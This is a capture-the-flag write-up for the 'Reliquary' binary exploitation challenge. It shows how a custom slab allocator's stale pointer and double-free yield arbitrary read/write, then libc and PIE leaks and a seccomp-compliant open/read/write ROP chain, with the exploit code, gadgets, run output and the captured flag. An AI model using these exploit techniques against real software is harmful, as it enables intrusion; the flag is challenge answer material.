# BYPASS CTF 2026 — Reliquary Solution Writeup

**Challenge:** Reliquary  
**Category:** Pwn / Binary Exploitation (inferred from the exploit)  
**Remote:** `20.207.193.56:9101`  
**Working directory:** `~/ctf/reliquary/reliquary`  
**Status:** Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.

---

# Pwn / Binary Exploitation

## 1. Reliquary

### Challenge Description

**Exact original challenge description:** Unavailable in the recovered conversation and files.

**Recovered identifiers:**

- Challenge name: `Reliquary` (supported by the working directory and remote executable name).
- Working directory: `~/ctf/reliquary/reliquary`
- Remote service: `20.207.193.56:9101`
- Remote process name: `/reliquary`
- Service prompt: `> the doors close.`
- Points, author and exact platform category metadata: Unavailable.

**Provided Resources:**

- A local challenge directory containing `reliquary`, `libc.so.6`, and `ld-linux-x86-64.so.2`.
- Remote TCP service at `20.207.193.56:9101`.
- `exploit.py` was created and iteratively modified in the local working directory. The full final source file is not attached in the recovered evidence.

### Solution

#### Challenge Overview

The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping allocations. The overlap was developed into an arbitrary read/write primitive. The exploit then leaked PIE and libc addresses, located the active `main` stack frame using `environ`, and overwrote the saved return address with a ROP chain. The chain used `openat`, `read`, and `write` to retrieve `/flag.txt` without requiring `execve`.

#### Tools Used

Confirmed from the recovered commands and script:

- Python 3
- Pwntools (`pwn`, `ELF`, `remote`, `p64`, `u64`, `p32`, `log`)
- GNU `objdump` for disassembly
- GDB for stack-frame inspection
- Shell utilities including `grep`, `sed`, and Python heredoc scripts for editing and running the exploit
- TCP connection through Pwntools

The challenge directory also contained the bundled loader and libc used for local ELF analysis. Other Kali utilities were available in the user's environment, but they are not listed as used for this particular solve without supporting evidence.

#### Initial Observations

The service exposed the following menu:

```text
[1]forge [2]inspect [3]reforge [4]discard [5]leave
```

The binary was a stripped x86-64 PIE executable. Its custom allocator used 48-byte (`0x30`) chunks and maintained a free-list head and allocation counter in global memory.

Recovered PIE-relative global layout:

| Offset | Purpose |
|---:|---|
| `0x4040` | 16-entry relic pointer table |
| `0x40c0` | Allocation counter |
| `0x40c8` | Free-list head |
| `0x40e0` | Start of slab arena |
| `0x70e0` | End of slab arena |

The arena contained 256 chunks of 48 bytes (`256 × 48 = 0x3000`). The `discard` operation pushed both metadata and data chunks onto the free list but did not clear the relic table entry. This left stale pointers accessible and made repeated use of discarded entries possible.

#### Technical Analysis

**Allocator flaw and overlap construction**

The allocator returned the free-list head and advanced the head using the first qword of the returned chunk. `discard` pushed the metadata chunk and its data chunk onto the free list but did not clear the corresponding table entry.

The following sequence was used to create the overlapping state:

```python
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))
```

After the first allocation, metadata occupied chunk C0 and data occupied C1. Discard placed C1 then C0 on the free list. The next forge reused C1 for new metadata and C0 for new data. The stale table entry still referred to C0. The 16-byte payload written into C0 set its first qwords to zero and 48, causing the stale entry to interpret the overlapped memory as metadata with a 48-byte length and a data pointer into the new metadata allocation.

**Arbitrary read and write**

The forged metadata could be rewritten so its data pointer referred to an arbitrary address and its length selected a read/write size up to 48 bytes.

Recovered primitives:

```python
def readmem(addr, size=48):
    assert 1 <= size <= 48
    payload = p64(0) + p64(size) + p64(addr) + p64(0) + b"\x00" * 16
    reforge(0, payload)
    return inspect(1, size)

def writemem(addr, data):
    assert 1 <= len(data) <= 48
    payload = p64(0) + p64(len(data)) + p64(addr) + p64(0) + b"\x00" * 16
    reforge(0, payload)
    reforge(1, data)
```

An arbitrary write was verified by modifying libc's `optind` value to `0x13371337`, reading it back, and restoring the original bytes. The exploit logged `Arbitrary write VERIFIED`.

**PIE leak**

The overlap disclosed a metadata pointer. The PIE base was calculated as:

```python
leak = inspect(0, 48)
meta_ptr = u64(leak[16:24])
pie = meta_ptr - 0x40e0
```

**libc leak**

The GOT entry for `read` was read using the arbitrary-read primitive:

```python
read_got = pie + 0x3fb8
read_addr = u64(readmem(read_got, 8))
libc.address = read_addr - libc.symbols["read"]
```

The exploit checked that the resulting libc base was page-aligned.

**Stack-frame discovery**

The exploit read libc's `environ` symbol to obtain an environment pointer. It scanned a `0x180`-byte region below that pointer for a saved return address equal to `pie + 0x1340` (the binary's `main` address). The candidate was accepted only if the saved return address at `candidate + 0x18` equaled `libc.address + 0x29d90` and the candidate stack canary's low byte was zero.

The corrected environment lookup was:

```python
environ_addr = libc.symbols["environ"]
envp = u64(readmem(environ_addr, 8))
```

The symbol was already relocated after assigning `libc.address`; adding the base again would have been incorrect.

**ROP and syscall constraints**

The seccomp policy permitted `openat`, `read`, `write`, and `exit` among a limited set of syscalls, but did not permit `execve`. The final chain therefore used a direct open/read/write sequence.

Gadgets recovered from the bundled libc included:

```python
G = {
    "ret": libc.address + 0x29cd6,
    "pop_rax": libc.address + 0x45e40,
    "pop_rdi": libc.address + 0x2a3e5,
    "pop_rsi": libc.address + 0x2be51,
    "pop_rdx_r12": libc.address + 0x11f277,
    "rax_to_rdi": libc.address + 0x164e3e,
    "syscall": libc.address + 0x91206,
}
```

The chain was written into the saved return slot in chunks of at most 48 bytes, then triggered by selecting menu option 5.

#### Solution Walkthrough

1. **Inspect the binary and allocator implementation.**

   The allocator, forge, inspect, reforge and discard routines were disassembled with commands including:

   ```bash
   objdump -d -Mintel --start-address=0x11e9 --stop-address=0x1340 ./reliquary
   objdump -d -Mintel --start-address=0x15a9 --stop-address=0x1833 ./reliquary
   ```

   This revealed the 48-byte chunk size, the free-list logic and the stale table pointer left behind by discard.

2. **Create the free-list overlap.**

   ```python
   forge(1, b"A")
   discard(0)
   forge(16, p64(0) + p64(48))
   ```

   The new metadata and old data chunks overlapped. Inspecting the stale entry disclosed a pointer into the PIE image.

3. **Calculate the PIE base.**

   ```python
   leak = inspect(0, 48)
   meta_ptr = u64(leak[16:24])
   pie = meta_ptr - 0x40e0
   ```

   Example runtime output from a successful run:

   ```text
   [+] PIE base: 0x55ad43884000
   ```

4. **Leak libc through the GOT.**

   ```python
   read_got = pie + 0x3fb8
   read_addr = u64(readmem(read_got, 8))
   libc.address = read_addr - libc.symbols["read"]
   ```

   Example output:

   ```text
   [+] read@libc: 0x70ba1f399760
   [+] libc base: 0x70ba1f285000
   ```

5. **Verify arbitrary write.**

   The exploit temporarily changed `optind` to `0x13371337`, read it back, and restored the original value:

   ```text
   [*] Stage 4: Testing arbitrary write
   [+] Arbitrary write VERIFIED
   ```

6. **Find and validate the main stack frame.**

   The script used `environ`, scanned for the saved `main` return context, and validated the canary and libc return address. Example output:

   ```text
   [*] Stage 5: Discovering main stack frame
   [+] Environment pointer: 0x7fff613ada58
   [*] Candidate: 0x7fff613ad920
   [*] Return: 0x70ba1f2aed90
   [*] Canary: 0x091dab96bb83cf00
   [+] Validated main frame: 0x7fff613ad920
   [+] Return slot: 0x7fff613ad938
   ```

7. **Use ROP to read the flag file.**

   An earlier attempt to read `/flag` returned `-2` (`ENOENT`). Further reads of process metadata confirmed the process command line and filesystem context but did not expose the flag path. A later batched `openat` diagnostic identified `/flag.txt` as the path that opened successfully. The final chain opened `/flag.txt`, read up to 4096 bytes, wrote the buffer to standard output, and exited.

   The final command was:

   ```bash
   python3 exploit.py REMOTE HOST=20.207.193.56 PORT=9101
   ```

   Captured successful output:

   ```text
   [+] Opening connection to 20.207.193.56 on port 9101: Done
   [*] Stage 1: Preparing allocator state
   [*] Stage 2: Leaking PIE
   [+] PIE base: 0x55ad43884000
   [*] Stage 3: Leaking libc
   [+] read@libc: 0x70ba1f399760
   [+] libc base: 0x70ba1f285000
   [*] Stage 4: Testing arbitrary write
   [+] Arbitrary write VERIFIED
   [*] Stage 5: Discovering main stack frame
   [+] Environment pointer: 0x7fff613ada58
   [*] Candidate: 0x7fff613ad920
   [*] Return: 0x70ba1f2aed90
   [*] Canary: 0x091dab96bb83cf00
   [+] Validated main frame: 0x7fff613ad920
   [+] Return slot: 0x7fff613ad938
   [*] Stage 6: Reading /flag.txt
   [*] ROP chain length: 280 bytes
   [+] Flag-reading chain written
   [+] Receiving all data: Done (4.02KB)
   [*] Closed connection to 20.207.193.56 port 9101

   [OUTPUT]

   > the doors close.
   BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
   ```

#### Solution Script / Proof of Concept

The complete final `exploit.py` was not attached as a file, so the full original script cannot be reproduced verbatim here. The following core operations are preserved from the recorded implementation:

```python
# Allocator overlap
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))

# PIE leak
leak = inspect(0, 48)
meta_ptr = u64(leak[16:24])
pie = meta_ptr - 0x40e0

# libc leak
read_got = pie + 0x3fb8
read_addr = u64(readmem(read_got, 8))
libc.address = read_addr - libc.symbols["read"]

# Final ROP syscall sequence
q(G["ret"])
q(G["pop_rax"], 257)                    # openat
q(G["pop_rdi"], (-100) & 0xffffffffffffffff)
q(G["pop_rsi"], path_addr)
q(G["pop_rdx_r12"], 0, 0)
q(G["syscall"])
q(G["rax_to_rdi"])                    # returned file descriptor -> rdi
q(G["pop_rax"], 0)                     # read
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 1)                     # write
q(G["pop_rdi"], 1)
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 60)                    # exit
q(G["pop_rdi"], 0)
q(G["syscall"])
```

The actual successful script wrote the 280-byte ROP chain to the validated saved return slot in 48-byte writes and triggered it with `choose(5)`. The excerpt above is a recovered core fragment, not a standalone exploit.

#### Result

The remote challenge service returned the flag:

```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

**Evidence:** `Pasted text(20261227-013122).txt` contains the final remote terminal output, including the verified arbitrary write, validated stack frame, ROP-chain length and flag. Additional terminal captures preserve earlier `/proc` reconnaissance. No platform submission/acceptance result was recovered.

---
